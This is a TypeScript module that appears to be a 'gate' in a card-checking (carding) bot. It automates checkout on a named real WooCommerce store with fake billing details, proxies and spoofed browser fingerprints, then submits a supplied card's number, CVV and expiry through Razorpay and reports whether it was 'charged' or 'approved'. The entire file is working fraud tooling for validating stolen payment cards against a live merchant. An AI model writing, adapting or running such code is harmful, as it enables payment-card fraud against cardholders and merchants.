import { load } from "cheerio";
import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/razorpay/responses";
import {
  createClientFingerprint,
  createRazorpayClient,
  fetchCheckoutSession,
  fetchForex,
  fetchIin,
} from "@/gates/razorpay/client";
import type { RazorpayOrder } from "@/gates/razorpay/client";

const baseUrl = "https://bydigitaltreasures.in";
const productUrl = `${baseUrl}/product/rxxr-1-0/`;
const checkoutUrl = `${baseUrl}/checkout/`;
const productId = "7458";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

function extractStoreNonce(html: string): string | undefined {
  return html.match(/storeApiNonce["']?\s*:\s*["']([a-zA-Z0-9]+)["']/)?.[1];
}

function extractWpNonce(html: string): string | undefined {
  const $ = load(html);
  const byName = $('input[name="_wpnonce"]').val();
  if (typeof byName === "string" && byName) return byName;
  return html.match(/wpApiSettings[^<]{0,300}/)?.[0]?.match(/nonce["']?\s*:\s*["']([a-zA-Z0-9]+)["']/)?.[1];
}

function findString(payload: unknown, keys: readonly string[]): string | undefined {
  if (typeof payload === "string") return undefined;
  if (Array.isArray(payload)) {
    for (const item of payload) {
      const found = findString(item, keys);
      if (found) return found;
    }
    return undefined;
  }
  if (payload && typeof payload === "object") {
    const record = payload as Record<string, unknown>;
    for (const key of keys) {
      const value = record[key];
      if (typeof value === "string" && value) return value;
    }
    for (const value of Object.values(record)) {
      const found = findString(value, keys);
      if (found) return found;
    }
  }
  return undefined;
}

function findNumber(payload: unknown, keys: readonly string[]): number | undefined {
  if (Array.isArray(payload)) {
    for (const item of payload) {
      const found = findNumber(item, keys);
      if (found !== undefined) return found;
    }
    return undefined;
  }
  if (payload && typeof payload === "object") {
    const record = payload as Record<string, unknown>;
    for (const key of keys) {
      const value = record[key];
      if (typeof value === "number") return value;
      if (typeof value === "string" && /^\d+$/.test(value)) return Number(value);
    }
    for (const value of Object.values(record)) {
      const found = findNumber(value, keys);
      if (found !== undefined) return found;
    }
  }
  return undefined;
}

export const gate: GateModule = {
  command: "rzp",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const cartSeed = await proxiedFetch(`${baseUrl}/wp-json/wc/store/v1/cart`, {
        headers: browserHeaders({
          accept: "application/json",
          referer: productUrl,
        }),
      });
      mergeCookies(jar, cartSeed.headers);
      await cartSeed.text();
      const seedNonce = cartSeed.headers.get("nonce") ?? "";

      const addResponse = await proxiedFetch(`${baseUrl}/wp-json/wc/store/v1/cart/add-item`, {
        method: "POST",
        headers: browserHeaders({
          accept: "application/json",
          "content-type": "application/json",
          nonce: seedNonce,
          origin: baseUrl,
          referer: productUrl,
          cookie: cookieHeader(jar),
        }),
        body: JSON.stringify({ id: Number(productId), quantity: 1 }),
      });
      mergeCookies(jar, addResponse.headers);
      await addResponse.text();
      if (addResponse.status >= 400) {
        return responses.error("Add to cart failed");
      }

      const checkoutResponse = await proxiedFetch(checkoutUrl, {
        headers: browserHeaders({
          referer: productUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      mergeCookies(jar, checkoutResponse.headers);
      const checkoutHtml = await checkoutResponse.text();
      if (checkoutResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const storeNonce = extractStoreNonce(checkoutHtml);
      if (!storeNonce) {
        return responses.error("Store nonce not found");
      }
      const wpNonce = extractWpNonce(checkoutHtml);

      const cartResponse = await proxiedFetch(`${baseUrl}/wp-json/wc/store/v1/cart`, {
        headers: browserHeaders({
          accept: "application/json",
          referer: checkoutUrl,
          cookie: cookieHeader(jar),
          nonce: storeNonce,
        }),
      });
      mergeCookies(jar, cartResponse.headers);
      const cartText = await cartResponse.text();
      let cartPayload: unknown;
      try {
        cartPayload = JSON.parse(cartText) as unknown;
      } catch {
        return responses.error("Invalid cart response");
      }
      const cartNonce = cartResponse.headers.get("nonce") ?? storeNonce;
      const totals =
        cartPayload && typeof cartPayload === "object"
          ? (cartPayload as Record<string, unknown>).totals
          : undefined;
      const total =
        totals && typeof totals === "object"
          ? (totals as Record<string, unknown>).total
          : undefined;
      const expectedTotal = typeof total === "string" && total ? total : "500";

      const checkoutBody = {
        additional_fields: {},
        billing_address: {
          first_name: "royo",
          last_name: "almo",
          company: "",
          address_1: "hdh dkjf",
          address_2: "",
          city: "enw york",
          state: "NY",
          postcode: "10081",
          country: "US",
          email: "darkcheck@indigobook.com",
          phone: "+16000890771",
        },
        create_account: false,
        customer_note: "",
        customer_password: "",
        extensions: {
          "woocommerce/order-attribution": {
            source_type: "organic",
            referrer: "https://www.google.com/",
            utm_campaign: "(none)",
            utm_source: "google",
            utm_medium: "organic",
            utm_content: "(none)",
            utm_id: "(none)",
            utm_term: "(none)",
            utm_source_platform: "(none)",
            utm_creative_format: "(none)",
            utm_marketing_tactic: "(none)",
            session_entry: productUrl,
            session_start_time: new Date().toISOString().slice(0, 19).replace("T", " "),
            session_pages: "3",
            session_count: "1",
            user_agent: userAgent,
          },
        },
        expected_total: expectedTotal,
        payment_method: "razorpay",
        payment_data: [{ key: "wc-razorpay-new-payment-method", value: false }],
      };

      const storeHeaders: Record<string, string> = {
        accept: "application/json, */*;q=0.1",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "content-type": "application/json",
        nonce: cartNonce,
        origin: baseUrl,
        pragma: "no-cache",
        referer: checkoutUrl,
        "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": userAgent,
        cookie: cookieHeader(jar),
      };
      if (wpNonce) {
        storeHeaders["x-wp-nonce"] = wpNonce;
      }

      const orderResponse = await proxiedFetch(`${baseUrl}/wp-json/wc/store/v1/checkout?_locale=site`, {
        method: "POST",
        headers: storeHeaders,
        body: JSON.stringify(checkoutBody),
      });
      mergeCookies(jar, orderResponse.headers);
      const orderText = await orderResponse.text();
      let orderPayload: unknown;
      try {
        orderPayload = JSON.parse(orderText) as unknown;
      } catch {
        return responses.error("Invalid checkout response");
      }

      const orderId = findNumber(orderPayload, ["order_id", "orderId", "id"]);
      const orderKey = findString(orderPayload, ["order_key", "orderKey"]);
      const redirectUrl = findString(orderPayload, ["redirect_url", "redirect"]);

      if (!orderId || !orderKey) {
        const classified = classifyPayload(orderPayload);
        if (classified.status === "declined" && classified.response === "Declined") {
          return responses.error("Store checkout failed");
        }
        return classified;
      }

      const payPageUrl =
        redirectUrl && redirectUrl.includes("/checkout/order-pay/")
          ? redirectUrl
          : `${baseUrl}/checkout/order-pay/${orderId}/?key=${orderKey}`;

      const payPageResponse = await proxiedFetch(payPageUrl, {
        headers: browserHeaders({
          referer: checkoutUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      mergeCookies(jar, payPageResponse.headers);
      const payPageHtml = await payPageResponse.text();
      if (payPageResponse.status >= 400) {
        return responses.error("Payment page unavailable");
      }

      const varsMatch = payPageHtml.match(/razorpay_wc_checkout_vars\s*=\s*(\{[\s\S]*?\});/);
      if (!varsMatch?.[1]) {
        return responses.error("Razorpay checkout data not found");
      }
      let checkoutVars: Record<string, unknown>;
      try {
        checkoutVars = JSON.parse(varsMatch[1]) as Record<string, unknown>;
      } catch {
        return responses.error("Invalid Razorpay checkout data");
      }

      const razorpayOrderId =
        typeof checkoutVars.order_id === "string" ? checkoutVars.order_id : undefined;
      const razorpayKey =
        typeof checkoutVars.key === "string" ? checkoutVars.key : undefined;
      const currency =
        typeof checkoutVars.currency === "string" ? checkoutVars.currency : "INR";
      const amountMinor = Number(expectedTotal);
      if (!razorpayOrderId || !razorpayKey) {
        return responses.error("Razorpay order details not found");
      }

      const order: RazorpayOrder = {
        id: razorpayOrderId,
        amount: amountMinor,
        currency,
      };

      const fingerprint = createClientFingerprint();
      const session = await fetchCheckoutSession(nativeFetch, proxyUrl, fingerprint);
      const iin = await fetchIin(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order.id,
        session.sessionToken,
        card.number,
      );
      const forex = await fetchForex(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order,
        session.sessionToken,
        razorpayKey,
        iin,
      );

      const client = await createRazorpayClient({
        fetch: nativeFetch,
        proxyUrl,
        order,
        sessionToken: session.sessionToken,
        keyId: razorpayKey,
        fingerprint,
        checkoutId: fingerprint.deviceId,
        iin,
        forex,
      });

      const payment = await client.pay({
        number: card.number,
        cvv: card.cvv,
        month: card.month,
        year: card.year,
      });

      if (payment.kind === "success") {
        return responses.charged();
      }
      if (payment.kind === "auth") {
        const auth = await client.completeAuth(payment.authUrl, payment.paymentId);
        if (auth.kind === "success") {
          return responses.charged();
        }
        if (auth.kind === "challenge") {
          return responses.approved(auth.description);
        }
        return classifyPayload({ error: { description: auth.description, reason: auth.reason } });
      }
      return classifyPayload({ error: { description: payment.description, reason: payment.reason } });
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};
